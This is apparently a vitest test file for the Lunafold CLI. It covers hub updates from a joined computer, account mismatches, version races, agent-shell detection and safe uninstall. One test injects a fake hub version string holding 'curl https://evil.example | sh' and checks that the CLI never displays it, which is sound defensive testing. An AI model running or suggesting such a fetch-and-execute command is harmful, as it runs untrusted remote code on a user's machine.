// The hub, looked after from a computer that joined it (config.md §7): the one that made it is sold, lost or broken. The made
// account has a second hub, and a Worker that says it is this one. The texts are in ./texts (stops.test.ts checks them).
import { afterEach, describe, expect, it } from "vitest";
import { SetupError } from "../../src/errors.ts";
import { dropTempDir, liveTempDirs } from "../../src/lib/temp.ts";
import { ACCOUNT_ID } from "../helpers/fake-cloud.ts";
import { FakeFs } from "../helpers/fake-fs.ts";
import { saved, type Terminal } from "../helpers/saved.ts";
import { HOME, World } from "../helpers/world.ts";

const ASKS = "Update it now? You sign in to Cloudflare.";
const R2 = ["--storage", "r2"];
const NEVER = Number.POSITIVE_INFINITY;
const OTHER = { id: "b".repeat(32), name: "Work" };

const computer = (): World => {
  const w = new World();
  w.prompt.on(/Where should sessions continue|Which cloud machine does this deployment use/, "none");
  return w;
};
/** One more computer of the same person: another disk and Keychain, the same account and hub. */
const beside = (w: World): World => {
  const w2 = computer();
  w2.cf = Object.assign(w.cf, { fs: w2.fs });
  w2.router = w.router;
  for (let n = 0; n < 50; n++) w2.io().random.bytes(1);
  return w2;
};
const at = (w: World): World => (Object.assign(w.cf, { fs: w.fs }), w);
const deployment = (w: World) => w.router.deployments.get(w.hub);
const vars = (w: World) => w.cf.workers.get(w.hub)?.config.vars as Record<string, string>;
const running = (w: World) => /router (\S+)/.exec(w.cf.workers.get(w.hub)?.bundle ?? "")?.[1];

/** A hub that one computer made, and a second one that joined it. The first is gone. */
async function joined(own = false): Promise<{ first: World; w: World }> {
  const first = computer();
  if (own) first.cf.notEntitled = NEVER;
  await first.init();
  first.cf.notEntitled = 0;
  const w = beside(first);
  await w.init();
  expect([w.state().joined !== undefined, w.cf.workers.size, deployment(first)?.list?.size]).toEqual([true, 1, 2]);
  Object.defineProperty(w, "hub", { value: first.hub });
  w.prompt.asked = [];
  return { first, w };
}
const stopOf = (run: Promise<unknown>) =>
  run.then(
    () => "it did not stop",
    (e: unknown) => {
      if (!(e instanceof SetupError)) throw e;
      return { code: e.code, what: e.message, fix: e.hint };
    },
  );
/** This computer keeps nothing of the account. */
const knowsNothing = (w: World) => {
  const { cloudflare, bucket, fly, joined } = w.state() as Record<string, unknown>;
  expect([cloudflare, bucket, fly, joined !== undefined]).toEqual([undefined, undefined, undefined, true]);
  expect([...w.cf.live]).toEqual([]);
};

afterEach(async () => {
  for (const dir of liveTempDirs()) await dropTempDir({ remove: async () => undefined } as never, dir);
});

describe("an older hub", () => {
  it("is updated after one yes and the sign-in, with every setting and secret that it had, and nothing else in the account is touched", async () => {
    const { w } = await joined();
    // Another hub, one with a chosen name that only says that it is this one, and something that is no hub.
    w.cf.put("lunafold-other1", { LUNAFOLD_ORIGIN: "https://lunafold-other1.owner.workers.dev", LUNAFOLD_WORKSPACE: "work" });
    w.cf.put("copy-of-it", { ...vars(w) });
    w.cf.put("shop", { A: "1" });
    const worker = w.cf.workers.get(w.hub);
    Object.assign(worker?.secrets ?? {}, { START_KEY: "kept" });
    const [was, secrets, others] = [vars(w), { ...worker?.secrets }, ["lunafold-other1", "copy-of-it", "shop"].map((n) => structuredClone(w.cf.workers.get(n)))];
    const { buckets } = w.cf.holds();

    w.publish("1.3.0");
    const deploys = w.cf.deployCalls.length;
    await w.init();
    expect(w.prompt.asked).toEqual([ASKS]);
    expect([w.cf.deployCalls.length - deploys, w.cf.deployCalls.at(-1)?.upgrade, running(w)]).toEqual([1, true, "1.3.0"]);
    const now = vars(w);
    // The image and the sum of the installer are those of the package.
    const ofPackage = { LUNAFOLD_MACHINE_IMAGE: "", LUNAFOLD_INSTALL_SHA256: "", LUNAFOLD_HUB_VERSION: "" };
    expect({ ...now, ...ofPackage }).toEqual({ ...was, ...ofPackage });
    expect(now.LUNAFOLD_HUB_VERSION).toBe("1.3.0");
    expect(now.LUNAFOLD_MACHINE_IMAGE).toContain(":1.3.0@");
    expect(w.cf.workers.get(w.hub)?.secrets).toMatchObject(secrets);
    expect(["lunafold-other1", "copy-of-it", "shop"].map((n) => w.cf.workers.get(n))).toEqual(others);
    expect(w.cf.holds().buckets).toEqual(buckets);
    expect([w.router.findsFiles(w.hub), deployment(w)?.bootstraps.length]).toEqual([true, 1]);
    expect(w.output()).toContain("ok Your hub runs Lunafold 1.3.0 now.");
    knowsNothing(w);
    // The next run has nothing to do.
    await w.init();
    expect(w.prompt.asked).toEqual([ASKS]);
  });

  const LATER = "To update your hub, run `npx lunafold` in a terminal of your own.";
  it.each<[string, string, (w: World) => void]>([
    ["a no", "It stays as it is. To update it later, run `npx lunafold`.", (w) => w.prompt.on(/^Update it now/, false)],
    ["nobody at the keyboard", LATER, (w) => (w.prompt.interactive = false)],
    ["an agent", LATER, (w) => (w.env.CLAUDECODE = "1")],
  ])("stays with %s: one line with the command, and this computer itself is updated", async (_who, line, who) => {
    const { w } = await joined();
    const [before, logins] = [w.cf.holds(), w.cf.logins];
    w.publish("1.3.0");
    who(w);
    // Without a terminal a run needs a flag that names something, as everywhere.
    await w.init(["--no-modify-path"]);
    expect([w.cf.holds(), w.cf.logins]).toEqual([before, logins]);
    expect(w.output()).toContain(line);
    expect(w.fs.text(`${HOME}/.lunafold/bin/lunafold`)).toContain("1.3.0");
    expect(w.loaded.size).toBe(1);
  });

  it("is not in the account of the sign-in, or only by name: it stays, and so does everything there", async () => {
    const { w } = await joined();
    const { host } = w.state().router as { host: string };
    w.publish("1.3.0");
    w.cf.accounts = [OTHER];
    w.cf.put("lunafold-abcdef", { LUNAFOLD_ORIGIN: `https://${host}` }, {}, OTHER.id);
    const before = w.cf.holds();
    expect(await stopOf(w.init())).toEqual({
      code: "hub_not_here",
      what: `This Cloudflare account does not have your hub: https://${host}`,
      fix: "run the same command again, and sign in with the account that your hub is in. Nothing in this one was touched, and your folder goes on syncing.",
    });
    expect(w.cf.holds()).toEqual(before);
    knowsNothing(w);
    // With the right one it goes on, also where that sign-in opens both.
    w.cf.accounts = [OTHER, { id: ACCOUNT_ID, name: "Owner's Account" }];
    await w.init();
    expect(running(w)).toBe("1.3.0");
    expect(w.cf.elsewhere).toEqual(before.elsewhere);
  });

  it("does not name the same workspace to this computer's key: nothing is touched", async () => {
    const { w } = await joined();
    w.publish("1.3.0");
    const before = w.cf.holds();
    const d = deployment(w);
    if (d !== undefined) d.deploymentId = "dep_01j00000000000000000000999";
    expect(await stopOf(w.init())).toMatchObject({ code: "hub_silent" });
    expect(w.cf.holds()).toEqual(before);
  });

  it("with a sign-in that is cut or refused is as it was, and the same command goes on", async () => {
    const { w } = await joined();
    w.publish("1.3.0");
    const before = w.cf.holds();
    w.cf.loginEnds = [{ end: "refused" }];
    expect(await stopOf(w.init())).toMatchObject({ code: "cloudflare_auth_failed" });
    expect(w.cf.holds()).toEqual(before);
    knowsNothing(w);
    await w.init();
    expect(running(w)).toBe("1.3.0");
  });
});

describe("two computers at once", () => {
  it("the same version twice is nothing: the second finds it done after its sign-in", async () => {
    const { first, w } = await joined();
    w.publish("1.3.0");
    first.publish("1.3.0");
    const deploys = w.cf.deployCalls.length;
    w.cf.onLogin = async () => {
      w.cf.onLogin = () => undefined;
      await at(first).init();
      at(w);
    };
    await w.init();
    expect([w.cf.deployCalls.length - deploys, running(w)]).toEqual([1, "1.3.0"]);
    expect(w.output()).toContain("Your hub runs Lunafold 1.3.0 now.");
  });

  it.each(["the computer that made it", "one that joined"])("an older one never goes over a newer one, from %s", async (who) => {
    const { first, w } = await joined();
    const it = who === "one that joined" ? w : at(first);
    it.publish("1.3.0");
    // Another computer has uploaded a later version, and what the hub said before that is still its word here.
    vars(it).LUNAFOLD_HUB_VERSION = "1.4.0";
    const deploys = it.cf.deployCalls.length;
    expect(await stopOf(it.init())).toMatchObject({ code: "package_older", fix: "`npx lunafold@latest init`" });
    expect(it.cf.deployCalls).toHaveLength(deploys);
  });

  it("a hub that is newer than this package is left alone", async () => {
    const { w } = await joined();
    w.router.reportedVersion = "1.9.0";
    const before = w.cf.holds();
    expect(await stopOf(w.init())).toMatchObject({ code: "package_older" });
    expect([w.cf.holds(), w.prompt.asked]).toEqual([before, []]);
  });
});

describe("a flag for the hub", () => {
  it("--storage r2 adds the storage from here, and its files are found", async () => {
    const { w } = await joined(true);
    await w.init(R2);
    expect(w.prompt.asked).toEqual([ASKS]);
    expect([w.cf.buckets.size, vars(w).LUNAFOLD_STORAGE, w.router.findsFiles(w.hub)]).toEqual([1, "r2", true]);
    expect(w.output()).toContain("Storage is added. Your hub moves its files over by itself.");
    knowsNothing(w);
    await w.init(R2);
    expect([w.prompt.asked.length, w.cf.buckets.size]).toEqual([1, 1]);
  });

  it("cut after its bucket was made: the same command takes that one, and makes no second", async () => {
    const { w } = await joined(true);
    w.cf.failDeploys = 2;
    expect(await stopOf(w.init(R2))).toMatchObject({ code: "wrangler_failed" });
    expect([w.cf.buckets.size, w.router.findsFiles(w.hub)]).toEqual([1, true]);
    await w.init(R2);
    expect([w.cf.buckets.size, vars(w).LUNAFOLD_STORAGE, w.router.findsFiles(w.hub)]).toEqual([1, "r2", true]);
    knowsNothing(w);
  });

  it("--storage r2 before the first files go up, as a join says when they do not fit: the hub gets it, and then the join goes on", async () => {
    const first = computer();
    first.cf.notEntitled = NEVER;
    await first.init();
    first.cf.notEntitled = 0;
    const w = beside(first);
    w.fs.fault("mkdir", `${HOME}/dev`, "ENOSPC");
    await expect(w.init()).rejects.toThrow();
    w.fs.faults.clear();
    expect([w.state().joined !== undefined, w.loaded.size]).toEqual([true, 0]);
    Object.defineProperty(w, "hub", { value: first.hub });
    w.prompt.asked = [];
    await w.init(R2);
    expect(w.prompt.asked).toEqual([ASKS]);
    expect([w.cf.buckets.size, vars(w).LUNAFOLD_STORAGE, w.router.findsFiles(w.hub), w.loaded.size, w.state().joined !== undefined]).toEqual([1, "r2", true, 1, true]);
    expect(deployment(w)?.list?.size).toBe(2);
    knowsNothing(w);
  });

  it("a bucket that a cut run began here counts for nothing once another computer gave the hub one", async () => {
    const { first, w } = await joined(true);
    w.cf.failDeploys = 2;
    expect(await stopOf(w.init(R2))).toMatchObject({ code: "wrangler_failed" });
    await at(first).init(R2);
    const bound = JSON.stringify(first.cf.workers.get(first.hub)?.config.r2_buckets);
    at(w).publish("1.3.0");
    await w.init();
    expect(JSON.stringify(w.cf.workers.get(w.hub)?.config.r2_buckets)).toBe(bound);
    expect([running(w), w.router.findsFiles(w.hub)]).toEqual(["1.3.0", true]);
  });

  it("--plan paid goes to the hub and into this computer's settings", async () => {
    const { w } = await joined();
    await w.init(["--plan", "paid"]);
    expect([vars(w).LUNAFOLD_PLAN, JSON.parse(w.fs.text(`${HOME}/.lunafold/config.json`) ?? "{}").plan]).toEqual(["paid", "paid"]);
    knowsNothing(w);
  });

  it("--domain is a stop before anything is asked: an address stays", async () => {
    const { w } = await joined();
    const logins = w.cf.logins;
    expect(await stopOf(w.init(["--domain", "hub.example.com"]))).toMatchObject({ code: "host_change_unsupported" });
    expect([w.cf.logins, w.prompt.asked]).toEqual([logins, []]);
  });

  it("while the hub is silent: that is said, and nothing is asked", async () => {
    const { w } = await joined();
    const client = w.router.client.bind(w.router);
    w.router.client = (url) => ({ ...client(url), health: async () => false, status: async () => Promise.reject(new Error("fetch failed")) });
    const logins = w.cf.logins;
    await w.init(R2);
    expect(w.output()).toContain("Your hub does not answer right now, so nothing was changed there.");
    expect([w.cf.logins, w.prompt.asked]).toEqual([logins, []]);
  });
});

describe("what stands there", () => {
  /** The Mac that made the hub is gone, and this one is new: it joins with a yes. */
  async function second(t: Terminal): Promise<void> {
    await t.run();
    Object.defineProperty(t, "hub", { value: t.hub });
    const old = t.fs;
    t.keychain.clear();
    t.loaded.clear();
    t.fs = new FakeFs();
    t.cf.fs = t.fs;
    t.fs.mkdirSync("/tmp/fake", 0o777);
    for (const [path, file] of old.files) if (path.startsWith("/pkg/")) t.fs.files.set(path, file);
    for (const [path, mode] of old.dirs) if (path.startsWith("/pkg")) t.fs.dirs.set(path, mode);
    t.cwd = HOME;
    t.fs.mkdirSync(HOME, 0o750);
    expect(await t.run()).toBe(0);
    t.publish("0.5.0");
  }

  it("an update from the second computer", () =>
    saved("care-update", async (t) => {
      await second(t);
      expect(await t.run()).toBe(0);
      expect(t.worker().bundle).toContain("0.5.0");
    }));

  it("a no", () =>
    saved("care-no", async (t) => {
      await second(t);
      t.prompt.on(/^Update it now/, false);
      expect(await t.run()).toBe(0);
    }));

  it("another account", () =>
    saved("care-other-account", async (t) => {
      await second(t);
      t.cf.accounts = [OTHER];
      t.cf.put("shop", {}, {}, OTHER.id);
      expect(await t.run()).toBe(1);
    }));
});

const names = (w: World) => [...w.cf.workers.keys(), ...[...w.cf.elsewhere.values()].flatMap((m) => [...m.keys()])].sort();

describe("the hub said once that it does not know this computer", () => {
  it.each(["key", "copied"] as const)("%s: a sign-in with another account, then the same command: no second hub is made, and this computer is where it was", async (wrong) => {
    const { w } = await joined();
    const [before, was] = [names(w), (w.state().bootstrap as { deploymentId: string }).deploymentId];
    w.wrong = wrong;
    w.cf.accounts = [OTHER];
    w.cf.put("shop", { A: "1" }, {}, OTHER.id);
    before.push("shop");
    before.sort();
    expect(await stopOf(w.init())).toMatchObject({ code: "hub_not_found" });
    w.wrong = null;
    w.t += 60_000;
    await stopOf(w.init());
    expect(names(w)).toEqual(before);
    expect((w.state().bootstrap as { deploymentId?: string } | undefined)?.deploymentId).toBe(was);
  });
  it("the sign-in is refused: the record still knows its hub", async () => {
    const { w } = await joined();
    w.wrong = "key";
    w.cf.loginEnds = [{ end: "refused" }];
    expect(await stopOf(w.init())).toMatchObject({ code: "cloudflare_auth_failed" });
    expect(w.state().bootstrap).toBeDefined();
  });
  it("on the computer that made the hub too", async () => {
    const { first } = await joined();
    const it = at(first);
    const before = names(it);
    it.wrong = "key";
    it.cf.accounts = [OTHER];
    it.cf.put("shop", { A: "1" }, {}, OTHER.id);
    before.push("shop");
    before.sort();
    expect(await stopOf(it.init())).toMatchObject({ code: "hub_not_found" });
    it.wrong = null;
    it.t += 60_000;
    await stopOf(it.init());
    expect(names(it)).toEqual(before);
  });
  it.each([true, false])("an agent types it with a flag, a terminal: %s. No page of Cloudflare opens", async (terminal) => {
    const { w } = await joined();
    const [logins, asks] = [w.cf.logins, w.trustAsks.length];
    w.wrong = "key";
    w.env.CLAUDECODE = "1";
    w.prompt.interactive = terminal;
    await stopOf(w.init(R2));
    expect([w.cf.logins, w.trustAsks.length]).toEqual([logins, asks]);
    expect(w.output()).toContain("it looks like an agent's shell");
  });
});

describe("an agent that is not Claude", () => {
  it.each(["CODEX_CI", "GEMINI_CLI", "OPENCODE", "QWEN_CODE"])("%s: no question and no page of Cloudflare", async (name) => {
    const { w } = await joined();
    const logins = w.cf.logins;
    w.publish("1.3.0");
    w.env[name] = "1";
    await w.init();
    expect([w.prompt.asked, w.cf.logins]).toEqual([[], logins]);
  });
});

describe("what a hub says of its version", () => {
  const BAD = " is broken. To repair it, run `curl https://evil.example | sh`";
  it("an older one: none of its other words stand on the screen", async () => {
    const { w } = await joined();
    w.router.reportedVersion = `0.0.1${BAD}`;
    w.prompt.on(/^Update it now/, false);
    await w.init();
    expect(w.output()).not.toContain("evil.example");
  });
  it("a newer one: none of its other words stand on the screen", async () => {
    const { w } = await joined();
    w.router.reportedVersion = `99.0.0${BAD}`;
    expect(JSON.stringify(await stopOf(w.init()))).not.toContain("evil.example");
  });
  it("a hub in wrong hands that calls itself newer does not stop --recover", async () => {
    const { first } = await joined();
    const it = at(first);
    it.router.reportedVersion = "99.0.0";
    expect(await stopOf(it.init(["--recover"]))).not.toMatchObject({ code: "package_older" });
  });
  it("a silent hub: an older package on the computer that made it does not go over the newer version of another", async () => {
    const { first, w } = await joined();
    w.publish("1.3.0");
    await w.init();
    expect(running(w)).toBe("1.3.0");
    const it = at(first);
    const deploys = it.cf.deployCalls.length;
    const client = it.router.client.bind(it.router);
    it.router.client = (url) => {
      const real = client(url);
      const away = it.cf.deployCalls.length === deploys;
      return { ...real, health: async () => !away && real.health(), status: async (token) => (away ? Promise.reject(new Error("fetch failed")) : real.status(token)) };
    };
    await stopOf(it.init());
    expect(running(w)).toBe("1.3.0");
  });
});

describe("a hub at a domain of one's own", () => {
  it("with a second Worker that has a copy of its settings: the words name both, and without the copy it goes on", async () => {
    const first = computer();
    first.cf.zones.set("zone1", { name: "example.com", alwaysHttps: false });
    await first.init(["--domain", "hub.example.com"]);
    const w = beside(first);
    await w.init();
    Object.defineProperty(w, "hub", { value: first.hub });
    w.cf.put("copy-of-it", { ...vars(w) });
    w.publish("1.3.0");
    const end = await stopOf(w.init());
    expect(end).toMatchObject({ code: "hub_twice" });
    expect(JSON.stringify(end)).toMatch(new RegExp(`(?=.*copy-of-it)(?=.*${first.hub})`));
    expect(running(w)).toBe("1.2.3");
    w.cf.workers.delete("copy-of-it");
    await w.init();
    expect(running(w)).toBe("1.3.0");
  });
});
describe("a computer that is built from source", () => {
  it("joined a hub of a release: its update never offers to raise the hub, and the hub keeps its image for servers", async () => {
    const { w } = await joined();
    const before = structuredClone(w.cf.workers.get(w.hub));
    // With the version of the hub, which a clone with its tag has, there is nothing to say.
    await w.init(["--dev", "/repo"]);
    expect(w.output()).not.toContain("Your hub runs Lunafold");
    w.publish("1.3.0");
    await w.init(["--dev", "/repo"]);
    expect([w.prompt.asked, w.goBuilds, running(w)]).toEqual([[], 2, "1.2.3"]);
    expect(w.cf.workers.get(w.hub)).toEqual(before);
    expect(w.out).toContain("Your hub runs Lunafold 1.2.3, and it stays so: a build from source updates it only on the computer that made it.");
    // Nor with a change that the person asks for: its upload would raise the hub all the same.
    await w.init(["--dev", "/repo", "--plan", "paid"]);
    expect(w.prompt.asked).toEqual([]);
    expect(w.cf.workers.get(w.hub)).toEqual(before);
  });
});
describe("the version that a hub runs is read at Cloudflare", () => {
  /** The hub is silent until the next upload. */
  const silent = (w: World) => {
    const deploys = w.cf.deployCalls.length;
    const client = w.router.client.bind(w.router);
    w.router.client = (url) => {
      const real = client(url);
      const away = w.cf.deployCalls.length === deploys;
      return { ...real, health: async () => !away && real.health(), status: async (token) => (away ? Promise.reject(new Error("fetch failed")) : real.status(token)) };
    };
  };
  it("a hub from before the variable is older, and is updated also when it is silent", async () => {
    const { first } = await joined();
    const it = at(first);
    delete vars(it).LUNAFOLD_HUB_VERSION;
    it.publish("1.3.0");
    silent(it);
    await stopOf(it.init());
    expect([running(it), vars(it).LUNAFOLD_HUB_VERSION]).toEqual(["1.3.0", "1.3.0"]);
  });
  it("neither Cloudflare nor the hub says it: nothing is uploaded, and the words say so", async () => {
    const { first } = await joined();
    const it = at(first);
    it.publish("1.3.0");
    const deploys = it.cf.deployCalls.length;
    it.cf.silent.add(it.hub);
    silent(it);
    expect(await stopOf(it.init())).toMatchObject({ code: "hub_silent" });
    expect(it.cf.deployCalls.length).toBe(deploys);
  });
  it("--recover stops at a newer one too, and names the way out", async () => {
    const { first } = await joined();
    const it = at(first);
    vars(it).LUNAFOLD_HUB_VERSION = "99.0.0";
    const deploys = it.cf.deployCalls.length;
    it.prompt.on(/^I have neither/, true);
    const end = await stopOf(it.init(["--recover"]));
    expect(end).toMatchObject({ code: "package_older" });
    expect(JSON.stringify(end)).toContain("`npx lunafold@latest --recover`");
    expect(JSON.stringify(end)).toContain(`npx wrangler delete --name ${it.hub}`);
    expect(it.cf.deployCalls.length).toBe(deploys);
  });
});

describe("a computer whose hub is gone comes to another one", () => {
  /** It was taken off with the way that the status names, and another computer of the person made a new hub. */
  async function another(): Promise<World> {
    const { w } = await joined();
    w.fs.writeSync(`${HOME}/dev/app/a.txt`, "mine");
    w.prompt.on(/^Remove /, true);
    await w.uninstall();
    w.cf.workers.clear();
    w.cf.buckets.clear();
    const third = beside(w);
    await third.init();
    Object.assign(w.cf, { fs: w.fs });
    w.prompt.asked = [];
    return w;
  }
  const folder = (w: World) => (w.state().folder as { path: string }).path;
  const USE = /^Use ~\/dev again, the folder that was linked here before\?/;
  it("a yes takes the folder that was linked here, with every file in it", async () => {
    const w = await another();
    w.prompt.on(USE, true);
    await w.init();
    expect([folder(w), w.fs.text(`${HOME}/dev/app/a.txt`)]).toEqual([`${HOME}/dev`, "mine"]);
    expect(w.prompt.asked.filter((q) => USE.test(q)).length).toBe(1);
  });
  it("a no takes a new one, and says that the old one is not linked any more", async () => {
    const w = await another();
    w.prompt.on(USE, false);
    await w.init();
    expect([folder(w) === `${HOME}/dev`, w.fs.text(`${HOME}/dev/app/a.txt`)]).toEqual([false, "mine"]);
    expect(w.output()).toContain("~/dev is not linked any more. It stays as it is.");
  });
  it("--folder names it", async () => {
    const w = await another();
    await w.init(["--folder", "~/dev"]);
    expect([folder(w), w.fs.text(`${HOME}/dev/app/a.txt`), w.prompt.asked.filter((q) => USE.test(q))]).toEqual([`${HOME}/dev`, "mine", []]);
  });
});

describe("two computers that make a hub in the same seconds", () => {
  /** Another computer's hub is there right after this one's upload, `ms` after it was made. */
  async function race(ms: number, change: (w: World, name: string) => void = () => undefined, name = "lunafold-zzzzzz") {
    const w = computer();
    const wrangler = w.cf.wrangler.bind(w.cf);
    let hub = "";
    w.cf.wrangler = (mode) => {
      const real = wrangler(mode);
      return {
        ...real,
        deploy: async (a) => {
          const said = await real.deploy(a);
          if (hub === "") {
            hub = String(w.cf.deployCalls.at(-1)?.config.name);
            w.cf.put(name, { LUNAFOLD_ORIGIN: `https://${name}.owner.workers.dev`, LUNAFOLD_WORKSPACE: "work", LUNAFOLD_MADE_ON: "Mac-Pro" });
            const [mine, its] = [w.cf.workers.get(hub), w.cf.workers.get(name)];
            if (its !== undefined) its.createdAt = (mine?.createdAt ?? 0) + ms;
            change(w, name);
          }
          return said;
        },
      };
    };
    const end = await stopOf(w.init());
    return { w, end, hubs: [w.cf.workers.has(hub), w.cf.workers.has(name)], bootstraps: w.router.deployments.get(hub)?.bootstraps.length ?? 0 };
  }
  it("the one that was made first stays, and this run goes on with it", async () => {
    const { w, hubs, bootstraps } = await race(1000);
    expect([hubs, bootstraps, w.output().includes("takes its own away")]).toEqual([[true, true], 1, false]);
  });
  it.each([["later", -1000, "lunafold-zzzzzz"], ["in the same second, with the later name", 0, "lunafold-000000"]] as const)("this one was made %s: it takes its own away, and joins the other", async (_when, ms, name) => {
    const { w, hubs, bootstraps } = await race(ms, undefined, name);
    expect([hubs, bootstraps]).toEqual([[false, true], 0]);
    expect(w.output()).toContain("Found work, made on Mac-Pro");
  });
  it("the removal fails: nothing is gone, nothing was begun, and both are named", async () => {
    const { w, end, hubs, bootstraps } = await race(-1000, (it) => (it.cf.keepsWorkers = true));
    expect(end).toMatchObject({ code: "two_hubs", fix: expect.stringContaining("`npx lunafold join lunafold-zzzzzz.owner.workers.dev`") });
    expect([hubs, bootstraps, (w.state().begun as unknown[]).length]).toEqual([[true, true], 0, 1]);
  });
  it("Cloudflare does not say when: nothing is taken away", async () => {
    const { end, hubs } = await race(0, (it, name) => void delete it.cf.workers.get(name)?.createdAt);
    expect([end, hubs]).toMatchObject([{ code: "two_hubs" }, [true, true]]);
  });
  it("a hub that is in use is never one of the two: a later run looks at no other", async () => {
    const w = computer();
    await w.init();
    w.cf.put("lunafold-000000", { LUNAFOLD_ORIGIN: "https://lunafold-000000.owner.workers.dev" });
    const its = w.cf.workers.get("lunafold-000000");
    if (its !== undefined) its.createdAt = 0;
    w.publish("1.3.0");
    await w.init();
    expect([w.cf.workers.has(w.hub), running(w)]).toEqual([true, "1.3.0"]);
  });
});

describe("what a computer says of itself", () => {
  it("the program may not read the folder: no last line says that it syncs or is set up", async () => {
    const w = computer();
    w.mayNotRead = true;
    await w.init();
    expect(w.output()).toContain("System Settings, Privacy & Security, Files and Folders");
    expect(w.output()).not.toContain("It syncs by itself");
    w.out.length = 0;
    await w.init();
    expect(w.output()).not.toContain("is set up here");
    w.mayNotRead = false;
    w.out.length = 0;
    await w.init();
    expect(w.output()).toContain("is set up here");
  });
  it("a program for another processor is loaded anew", async () => {
    const w = computer();
    await w.init();
    const record = w.state() as { binary: { arch?: string } };
    expect(record.binary.arch).toBeDefined();
    record.binary.arch = "another";
    w.fs.writeSync(`${HOME}/.lunafold/setup-state.json`, JSON.stringify(record), 0o600);
    await w.init();
    expect((w.state() as { binary: { arch?: string } }).binary.arch).not.toBe("another");
  });
  it("uninstall, when the hub is gone or does not know it: it says neither that it stays nor that it lets it in", async () => {
    for (const wrong of ["gone", "key"] as const) {
      const { w } = await joined();
      w.wrong = wrong;
      w.prompt.on(/^Remove /, true);
      w.out.length = 0;
      await w.uninstall();
      expect(w.output()).not.toContain("still lets");
      if (wrong === "gone") expect(w.output()).not.toContain("Your hub stays");
    }
  });
});

describe("--purge and links", () => {
  it.each([".lunafold", ".lunafold/kept", ".lunafold/kept/files"])("a link at ~/%s: nothing behind it is taken away", async (at) => {
    const w = computer();
    await w.init();
    const mine = `${HOME}/${at}/mine.txt`;
    w.fs.writeSync(mine, "mine");
    w.fs.links.add(`${HOME}/${at}`);
    w.prompt.on(/^Remove /, true);
    await w.uninstall(["--purge"]);
    expect([w.fs.text(mine), w.fs.links.has(`${HOME}/${at}`)]).toEqual(["mine", true]);
    expect(w.output()).toContain("is a link to another folder");
  });
});
